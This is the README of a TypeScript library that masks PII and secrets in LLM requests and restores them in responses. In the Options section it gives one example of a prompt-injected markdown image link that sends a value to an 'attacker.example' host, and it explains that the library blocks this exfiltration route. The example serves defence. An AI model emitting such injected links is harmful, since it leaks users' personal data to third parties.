<div align="center">

# taintward (TypeScript)

**The model sees `<EMAIL_1>`. Your code gets the real address.**

Keeps PII and secrets out of your LLM calls: Vercel AI SDK middleware, the
OpenAI and Anthropic clients, Mastra agents and embeddings.

[Main project](https://github.com/DCchoudhury15/Taintward) ·
[Docs](https://dcchoudhury15.github.io/Taintward/) ·
[Threat model](https://dcchoudhury15.github.io/Taintward/threat-model/)

</div>

---

## Quick look

```ts
import { openai } from "@ai-sdk/openai";
import { generateText, wrapLanguageModel } from "ai";
import { taintwardMiddleware } from "taintward/ai-sdk";

const model = wrapLanguageModel({
  model: openai("gpt-4.1"),
  middleware: taintwardMiddleware(),
});

const { text } = await generateText({
  model,
  prompt: "Write a short note to alice.lee@example.com about invoice 4411.",
});
```

```text
sent to the model : Write a short note to <EMAIL_1> about invoice 4411.
model answers     : Hi, this is a note for <EMAIL_1> ...
`text` you get    : Hi, this is a note for alice.lee@example.com ...
```

<table>
<tr>
<td align="center" width="33%"><h3>~3 ms</h3>per call<br/><sub>0.8 KB payload, p50</sub></td>
<td align="center" width="33%"><h3>745 of 745</h3>test cases match<br/><sub>the Python detector</sub></td>
<td align="center" width="33%"><h3>0</h3>runtime dependencies on <code>ai</code><br/><sub>types only</sub></td>
</tr>
</table>

## What it covers

| | |
|---|---|
| **Prompt** | system, user and assistant text, reasoning, tool call inputs, tool results (text and JSON), text files, file names and document titles |
| **Settings** | the id of your user, metadata, instructions and other text next to the prompt, also in `providerOptions` |
| **Conversations** | a value keeps its placeholder while the conversation goes on, also on another server; Claude's signed thinking goes back unchanged |
| **Answer** | text, reasoning and tool call arguments are restored before your code sees them |
| **Streaming** | `streamText` works; a placeholder split across chunks is held back and restored whole |
| **Tools** | your tool's `execute` gets the real values, not placeholders |
| **Model mistakes** | forms like `[EMAIL_1]`, `EMAIL_1` or `<EMAIL_1>` are still restored |
| **Clients** | `protectOpenAI` and `protectAnthropic` for the official JS clients, and Mastra agents through the middleware |
| **Embeddings** | texts sent to an embedding model are masked (`taintwardEmbeddingMiddleware`, OpenAI `embeddings.create`) |

It finds emails, IP and MAC addresses, phone numbers (also with a `+`
country code, in a North American format such as `(212) 736-5000`, or after a
phone word in seven languages), US SSNs and ITINs, cards, IBANs and Bitcoin
addresses (checksums checked), national ids with a check digit (Aadhaar, PAN,
codice fiscale, DNI / NIE, French NIR, Swiss AHV, UK National Insurance and
NHS), US driver's licenses, ids after an id word ("Passnummer", "passport"),
US and European street addresses, AWS keys, GitHub tokens, JWTs, private keys,
API keys and inline passwords, with the same rules as the Python SDK (checked
against it on 745 cases). Names are found after a title, label, greeting,
"my name is" or sign-off ("Dr. Anna Roth", "Name: ...", "Dear Anna,") or under
a name key (`first_name`).

## Install

```bash
npm install taintward
```

To use a change that is not released yet, build it from the repo:

```bash
git clone https://github.com/DCchoudhury15/Taintward
cd Taintward/packages/taintward-js
npm ci && npm run build && npm pack      # then: npm install ./taintward-0.1.1.tgz
```

Needs Node 20 or newer and `ai` 7 (`@ai-sdk/provider` 4).

## Options

```ts
taintwardMiddleware({
  placeholders: true,   // false: send [PII] / [SECRET] masks instead
  instruction: true,    // add one system line asking the model to copy placeholders exactly
  strict: false,        // true: throw PlaceholderRestoreError if a placeholder cannot be restored
  map: undefined,       // pass a PlaceholderMap to keep numbering across calls
  restoreInUrls: false, // true: also restore placeholders inside link and image addresses
  onReport: (r) => {},  // see which placeholders the model rewrote, broke, invented or left in links
});
```

Placeholders inside a link or image address in the answer
(`![x](https://attacker.example/?d=<SSN_1>)`) are not restored, so an
injected link cannot carry the real value out. They show up in the report
as `blocked`. `TAINTWARD_RESTORE_IN_URLS=1` also turns this off.

JSON (tool call arguments, `generateObject`, an answer that is a JSON
document) stays as the model wrote it: only the placeholders change, also in
keys, and a value with a quote in it is escaped.

The instruction line and the tolerant restore are on by default. Together
they raised fully restored answers with small models from 2 in 5 to about
3 in 4 in the
[Python evaluation](https://dcchoudhury15.github.io/Taintward/placeholders-eval/).

## OpenAI and Anthropic clients

```ts
import OpenAI from "openai";
import Anthropic from "@anthropic-ai/sdk";
import { protectAnthropic, protectOpenAI } from "taintward";

const openai = protectOpenAI(new OpenAI());       // chat, responses, parse(), stream(), embeddings
const anthropic = protectAnthropic(new Anthropic()); // messages.create, parse(), stream(), countTokens, and beta.messages
```

On OpenAI also: `beta.responses`, the older `completions.create` (also
streamed), `responses.compact`, background answers and `conversations`, whose
answers are restored, and `moderations.create`, `decisions.create` and
`responses.inputTokens.count` (their answer is a label or a number, so only the
request is redacted).

Not covered: calls that store data with the provider for later use, where
placeholders could not be restored (OpenAI assistants, threads, agents,
vector stores, files for purposes other than batch; Anthropic agents, memory
stores, skills, file uploads), and audio, image, video, realtime and websocket
calls. Keep personal data out of these.

A client made with `client.withOptions(...)` is protected too. Besides the
conversation, `prediction`, `metadata`, `user`, `safety_identifier`,
`prompt_cache_key` and the variables of a stored prompt are redacted, with
every kind of call (an opaque id such as `u_8841` is left as it is). A request
that cannot be read (bytes, a form, a stream) is refused with a `TypeError`,
and one that contains itself or is nested too deep with a `RangeError`. Anthropic batch requests are sent with one-way masks, since
a batch answer could not be restored later. OpenAI batch files uploaded with
`client.files.create({ file, purpose: "batch" })` get the same masks; a batch
file it cannot read is not sent (`BatchFileError`). `client.uploads.create`
with `purpose: "batch"` is refused with `BatchFileError`, because a file sent
in parts cannot be masked as a whole; use `client.files.create` for it.

The patch is on that client object. Requests are redacted, answers (also
streamed ones) are restored, and the calls still return the SDK's own
promise, so `.withResponse()` keeps working; `.asResponse()` gives the raw
HTTP response, which is not restored. Takes the same options as the
middleware except `map`.

## Conversations

A model can know placeholders that a request does not show: from its hidden
reasoning, or from messages that your app has left out. So a value keeps its
placeholder while the conversation goes on, and no other value gets it.

- **AI SDK middleware:** works in every process and on every server. It puts a
  mark next to the parts of an answer (`providerMetadata.taintward`), with no
  private value in it. Keep the messages with these details, as the AI SDK
  gives them to you. The mark is not signed.
- **`protectOpenAI` and `protectAnthropic`:** the process remembers it. For most
  answers it keeps only a hash of each value. When the provider keeps the
  conversation (`previous_response_id`, `conversation`, message threads), it
  keeps the values, in memory only, and drops the oldest first.
- **In another process**, or after a restart, a placeholder that nobody can read
  stays in the answer. You never get the value of another person. With the
  plain Anthropic client and signed thinking, a request can then be refused
  when the model made up a value in front of its thinking: leave out the old
  thinking blocks there.

## Mastra

A Mastra agent takes an AI SDK model, so wrap it:

```ts
import { Agent } from "@mastra/core/agent";
import { wrapLanguageModel } from "ai";

const agent = new Agent({
  id: "support", name: "support", instructions: "Help the user.",
  model: wrapLanguageModel({ model: openai("gpt-4.1"), middleware: taintwardMiddleware() }),
});
```

## Embeddings

```ts
import { embedMany, wrapEmbeddingModel } from "ai";
import { taintwardEmbeddingMiddleware } from "taintward/ai-sdk";

const model = wrapEmbeddingModel({
  model: openai.embedding("text-embedding-3-small"),
  middleware: taintwardEmbeddingMiddleware(),
});
```

Texts are masked (`[PII]`), not given placeholders, because an embedding can
be turned back into text. Store the masked text in your vector store too
(`redactPayload(text, "rag")`).

## Without the AI SDK

The detector and redaction work on any value:

```ts
import { PlaceholderMap, Tokenizer, redactPayload, redactString } from "taintward";

redactPayload({ ssn: "234-12-1234", note: "call +1 415 555 0134" }, "external");
// { ssn: "[PII]", note: "call [PII]" }

const map = new PlaceholderMap();
const prompt = redactString("Email bob@example.com", "llm", { placeholders: map });
// "Email <EMAIL_1>"
map.restoreText("Sent to <EMAIL_1>");
// "Sent to bob@example.com"
map.restoreJson('{"to":"<EMAIL_1>"}'); // JSON that a program reads
// '{"to":"bob@example.com"}'

// Internal sinks can get reversible FF1 tokens, the same as the Python SDK's
// for the same key (TAINTWARD_FPE_KEY or new Tokenizer({ key })).
const tokenizer = new Tokenizer({ key: process.env.TAINTWARD_FPE_KEY });
const row = redactPayload({ ssn: "234-12-1234" }, "internal", { internal: "token", tokenizer });
tokenizer.reverse(row.ssn); // "234-12-1234"
```

## Limits

- **Names only with a signal.** The Python SDK uses spaCy for names and
  places; this package finds a name only after a title, label, greeting,
  "my name is" or sign-off (in seven languages), or under a name key.
  `Alice Lee wrote the report` and `I am Alice Lee` are sent as they are, and
  places are not looked for.
- **Anthropic's own tracing.** With the Anthropic SDK's tracing in
  `content` mode (off by default), the spans of its tool runner have what your
  tools get and return, with the real values.
- **The AI SDK's telemetry** sees real values. Set `recordInputs: false` and
  `recordOutputs: false`.
- **Files.** Text files in the prompt are read. Images, PDFs and files behind an
  address are not scanned.
- **Tool definitions** (names, descriptions, schemas) are sent as they are.
- **Very large values are masked whole.** A string over
  `TAINTWARD_DETECT_MAX_CHARS` characters (default 500000, `0` turns the
  limit off) is not scanned: tools get `[SECRET]`, the model gets
  `<TOO_LARGE_1>`. A value a recognizer fails on is handled the same way
  (`<UNSCANNED_1>`).
- **Values split across fields** (`{"ssn_area": "234", "ssn_group": "12",
  "ssn_serial": "1234"}`, a card number as a list of groups, an AWS key in
  two halves) are joined and found in objects and arrays, as in the Python
  SDK (`TAINTWARD_SPLIT_VALUES=0` turns it off).
- **JSON in strings and text.** A string that is a JSON object or array (tool
  call arguments, tool results, also one inside another) is read key by key.
  In other text (JSON after a few words, in a code block, one object per
  line) `"key": "value"` pairs get the same key rules, with two limits,
  because examples and schemas look the same there: a password needs a digit
  or a symbol, and a name under a plain `name` key needs two words.
  `TAINTWARD_JSON_TEXT=0` turns both off.
- **Placeholders reveal type and count.** `<EMAIL_2>` tells the model there
  are two emails.

More in the [threat model](https://dcchoudhury15.github.io/Taintward/threat-model/).

## Development

```bash
npm ci
npm run typecheck
npm test                    # unit tests, AI SDK, OpenAI, Anthropic and Mastra tests, cross-check with Python
npm run crosscheck:python   # refresh the Python fixtures (needs the repo's .venv)
npm run build
```

Apache-2.0
